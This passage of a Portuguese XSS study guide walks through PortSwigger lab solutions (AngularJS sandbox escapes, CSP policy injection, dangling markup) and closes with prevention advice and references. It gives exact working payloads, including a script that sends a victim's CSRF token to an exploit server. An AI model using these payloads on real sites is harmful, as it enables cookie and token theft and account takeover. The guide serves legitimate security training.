**Como funciona:**
- `throw/**/onerror=alert` usa comentário `/**/` como espaço
- `onerror=alert` define o handler de erro
- `throw 1337` lança uma exceção com valor `1337`
- O `onerror` captura a exceção e chama `alert(1337)`

**Outra variante:**
```javascript
javascript:x={toString:()=>{throw onerror=alert,1337}},x+''
```

**Contexto do XSS:** URL JavaScript, sem parênteses, uso de `throw` e `onerror` para execução

---

### Lab 27 — Reflected XSS with AngularJS sandbox escape without strings

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings

**Objetivo:** Escapar o sandbox AngularJS e executar `alert(1)` sem usar a função `$eval` e sem usar strings literais.

**Contexto:** A aplicação usa AngularJS com o sandbox ativo. `$eval` está bloqueado. Não é possível usar strings (aspas simples ou duplas são bloqueadas/escapadas). O XSS é refletido no contexto de expressão AngularJS.

**Conceito do sandbox AngularJS:**
O AngularJS sandbox tenta impedir o acesso a objetos perigosos como `window`, `document`, `Function`. Faz isso analisando expressões e bloqueando certas propriedades.

**Técnica para escape sem strings:**
1. Usar `toString()` para gerar strings sem usar aspas
2. Sobrescrever `charAt` no prototype de String para burlar a análise de expressões do sandbox
3. Usar `String.fromCharCode()` para construir strings a partir de códigos de caracteres

**Payload exato:**
```
1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**Decodificando o payload:**
- `toString().constructor` → acessa o construtor de String (a classe `String`)
- `.prototype.charAt=[].join` → sobrescreve `charAt` com `Array.join`, quebrando a análise do sandbox
- `[1]|orderBy:` → usa o filtro `orderBy` do AngularJS
- `toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)` → gera a string `x=alert(1)` usando códigos ASCII sem usar aspas:
  - 120 = 'x', 61 = '=', 97='a', 108='l', 101='e', 114='r', 116='t', 40='(', 49='1', 41=')'
- `=1` → o `orderBy` usa a expressão gerada como função de ordenação

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)%3d1
```

**Contexto do XSS:** Client-Side Template Injection, AngularJS sandbox escape, construção de payload sem strings literais

---

### Lab 28 — Reflected XSS with AngularJS sandbox escape and CSP

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp

**Objetivo:** Escapar o sandbox AngularJS, bypassar a CSP e executar `alert(document.cookie)`.

**Contexto:** Aplicação usa AngularJS com sandbox E tem CSP habilitada. CSP impede carregamento de scripts externos e inline scripts. Porém, o AngularJS processa event handlers via `ng-*` diretivas.

**Técnica — ng-focus com $event.composedPath():**
No Chrome, o objeto `$event` (evento AngularJS) tem uma propriedade `composedPath()` que retorna um array com todos os elementos no caminho do evento, terminando sempre em `window`. 

O filtro `orderBy` itera sobre esse array e avalia expressões. Quando alcança `window`, a expressão é avaliada no escopo global.

**Payload exato (para a URL de busca do lab):**
```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
```

**Payload para o exploit server:**
```html
<script>
location='https://[LAB-ID].web-security-academy.net/?search=<input id=x ng-focus=$event.composedPath()|orderBy:\'(z=alert)(document.cookie)\'>#x';
</script>
```

**Como funciona passo a passo:**
1. `<input id=x>` cria um elemento focalizável com id "x"
2. `ng-focus=...` adiciona handler AngularJS para o evento focus
3. `#x` no final da URL faz o navegador focar automaticamente no elemento com id "x"
4. Quando focado, AngularJS avalia a expressão: `$event.composedPath()|orderBy:'(z=alert)(document.cookie)'`
5. `$event.composedPath()` retorna o array de elementos do evento, terminando com `window`
6. O filtro `orderBy` itera o array, avaliando `(z=alert)(document.cookie)` para cada elemento
7. Quando a iteração chega em `window`, `z=alert` é executado no escopo de `window`
8. `z(document.cookie)` chama `alert(document.cookie)`

**Por que bypassa o CSP:**
A CSP bloqueia scripts inline, mas o AngularJS processa diretivas `ng-*` como parte do seu framework, que já está carregado na página (origin permitida).

**Funciona apenas no Chrome** (due ao `composedPath()`).

**Contexto do XSS:** CSTI AngularJS, sandbox escape + CSP bypass, Chrome-specific

---

### Lab 29 — Reflected XSS protected by very strict CSP, with dangling markup attack

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack

**Objetivo:** Roubar o token CSRF da vítima usando dangling markup e usá-lo para alterar o email para `hacker@evil-user.net`.

**Contexto:** Existe XSS refletido mas a CSP é extremamente restritiva — bloqueia todos os scripts (inline e externos). Não é possível executar JavaScript. Porém, pode-se injetar HTML.

**O que é Dangling Markup (Marcação Pendente):**
É uma técnica onde se injeta HTML que "captura" conteúdo da página dentro de um atributo, que é então enviado para um servidor externo quando o browser tenta carregar um recurso (imagem, etc.).

**Estrutura da vulnerabilidade:**
- O input é refletido em uma página que também contém um token CSRF em um formulário
- A CSP não bloqueia carregamento de imagens (ou permite ao menos o servidor do atacante)

**Payload para injetar na URL (parâmetro email):**
```
"><a href="https://EXPLOIT-SERVER.exploit-server.net/steal">Clique aqui para atualizar seu e-mail</a><base target='
```

**O que isso faz:**
```html
<!-- Formulário original com campo de email: -->
<input type="text" name="email" value=""><a href="https://EXPLOIT-SERVER/steal">Clique aqui</a><base target='
<!-- Resto do HTML, incluindo o token CSRF: -->
<input type="hidden" name="csrf" value="TOKEN_CSRF_AQUI">
<!-- Mais HTML até fechar a aspa: -->
<button>Submit</button>'/>
```

O `<base target='` abre uma aspa que "captura" todo o HTML seguinte até encontrar a próxima aspa, incluindo o token CSRF.

**Payload completo para o exploit server:**
```html
<script>
if(window.name) {
  new Image().src='https://EXPLOIT-SERVER.exploit-server.net/steal?token='+encodeURIComponent(window.name);
} else {
  location = 'https://[LAB-ID].web-security-academy.net/my-account?email=%22%3E%3Ca%20href%3D%22https%3A%2F%2FEXPLOIT-SERVER%2Fexploit%22%3EClique%3C%2Fa%3E%3Cbase%20target%3D%27';
}
</script>
```

**Fluxo do ataque:**
1. Vítima acessa o exploit server
2. Script redireciona a vítima para a URL vulnerável com o dangling markup
3. A vítima clica no link "Clique" injetado
4. O `target='...'` do `<base>` faz o token CSRF aparecer no `window.name` do frame/janela aberta
5. O exploit server lê o `window.name` e exfiltra o token
6. Com o token, o atacante faz requisição para alterar o email da vítima

**Contexto:** XSS + dangling markup attack, bypass de CSP via HTML injection (sem JavaScript)

---

### Lab 30 — Reflected XSS protected by CSP, with CSP bypass

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass

**Objetivo:** Executar `alert(document.cookie)` bypassando a CSP via injeção de política.

**Contexto:** A aplicação tem XSS refletido mas é protegida por CSP. A CSP é construída dinamicamente usando um parâmetro da requisição (`token`), o que permite injetar diretivas adicionais na política.

**CSP original (aproximada):**
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; report-uri /csp-report?token=TOKEN
```

**Vulnerabilidade:** O parâmetro `token` é refletido na diretiva `report-uri`. Se injetarmos um ponto-e-vírgula seguido de uma nova diretiva, ela é adicionada à política.

**Técnica — script-src-elem:**
O Chrome introduziu a diretiva `script-src-elem`, que controla especificamente elementos `<script>`. Crucialmente, quando presente, ela sobrescreve o `script-src` existente.

**Payload de injeção na CSP (parâmetro token):**
```
;script-src-elem 'unsafe-inline'
```

**CSP resultante:**
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; report-uri /csp-report?token=;script-src-elem 'unsafe-inline'
```

Agora `script-src-elem 'unsafe-inline'` está ativo, permitindo scripts inline.

**Payload XSS (parâmetro search):**
```html
<script>alert(document.cookie)</script>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<script>alert(document.cookie)</script>&token=;script-src-elem 'unsafe-inline'
```

**Passo a passo:**
1. Acesse o lab e observe a URL com parâmetros `search` e `token`
2. Veja o header `Content-Security-Policy` na resposta via Burp
3. Identifique que `token` é refletido no `report-uri`
4. Injete `;script-src-elem 'unsafe-inline'` no parâmetro `token`
5. Injete `<script>alert(document.cookie)</script>` no parâmetro `search`
6. A CSP é bypassada e o alert executa

**Funciona apenas no Chrome** (suporte ao `script-src-elem`).

**Contexto:** CSP bypass via policy injection, diretiva `script-src-elem`, Chrome-specific

---

## 9. Prevenção e Mitigações

### 9.1 Codificação de Output (Output Encoding)

A defesa principal contra XSS é codificar o output de acordo com o contexto:

| Contexto | Técnica |
|----------|---------|
| HTML (entre tags) | Encode `< > & " ' /` |
| Atributo HTML | Encode todos os caracteres não-alfanuméricos |
| JavaScript | Codificação Unicode (`\uXXXX`) |
| URL | URL encoding (`%XX`) |
| CSS | Codificação CSS |

### 9.2 Validação de Input

- Validar o tipo e formato dos dados esperados
- Aplicar validação no servidor (não apenas no cliente)
- Usar listas de permissões (allowlist) em vez de listas de bloqueio
- Rejeitar dados com estrutura inválida

### 9.3 Content Security Policy (CSP)

Uma CSP bem configurada pode prevenir execução de XSS:

```
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' 'nonce-RANDOM_NONCE';
  object-src 'none';
  base-uri 'self';
  frame-ancestors 'none';
```

Pontos importantes:
- Use `nonce` ou `hash` em vez de `unsafe-inline`
- Configure `object-src 'none'` para bloquear plugins
- Configure `base-uri 'self'` para impedir injeção de `<base>`
- Use `frame-ancestors 'none'` para impedir clickjacking

### 9.4 Flags de Cookies

```
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

- `HttpOnly`: JavaScript não consegue ler o cookie
- `Secure`: Cookie só enviado via HTTPS
- `SameSite=Strict`: Cookie não enviado em requisições cross-site

### 9.5 Usar Templates Seguros

Prefira frameworks que fazem escape automático:
- React: JSX faz escape automático (use `dangerouslySetInnerHTML` com cuidado)
- Angular: Binding de dados `{{}}` é seguro; evite `bypassSecurityTrust*`
- Vue: `v-html` é perigoso; use `{{ }}` para dados não confiáveis

---

## 10. Referências

**PortSwigger Web Security Academy:**
- [XSS Overview](https://portswigger.net/web-security/cross-site-scripting)
- [XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- [Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)
- [Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored)
- [DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
- [XSS Contexts](https://portswigger.net/web-security/cross-site-scripting/contexts)
- [Exploiting XSS](https://portswigger.net/web-security/cross-site-scripting/exploiting)
- [CSP](https://portswigger.net/web-security/cross-site-scripting/content-security-policy)

**Pesquisa PortSwigger:**
- [Bypassing CSP with policy injection](https://portswigger.net/research/bypassing-csp-with-policy-injection)
- [XSS without HTML: CSTI with AngularJS](https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs)
- [Using form hijacking to bypass CSP](https://portswigger.net/research/using-form-hijacking-to-bypass-csp)
- [DOM-based AngularJS sandbox escapes](https://portswigger.net/research/dom-based-angularjs-sandbox-escapes)

**Labs individuais (URLs oficiais):**
- Lab 01: https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded
- Lab 02: https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded
- Lab 03: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink
- Lab 04: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink
- Lab 05: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink
- Lab 06: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event
- Lab 07: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded
- Lab 08: https://portswigger.net/web-security/cross-site-scripting/stored/lab-href-attribute-double-quotes-html-encoded
- Lab 09: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded
- Lab 10: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element
- Lab 11: https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression
- Lab 17: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked
- Lab 18: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked
- Lab 19: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed
- Lab 20: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag
- Lab 21: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped
- Lab 22: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped
- Lab 23: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped
- Lab 24: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-template-literal-angle-brackets-single-double-quotes-backslash-backticks-escaped
- Lab 25: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked
- Lab 26: https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked
- Lab 27: https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings
- Lab 28: https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
- Lab 29: https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack
- Lab 30: https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass

---

*Documento criado para fins educacionais e de pesquisa em segurança. Todos os labs são ambientes controlados da PortSwigger Web Security Academy.*
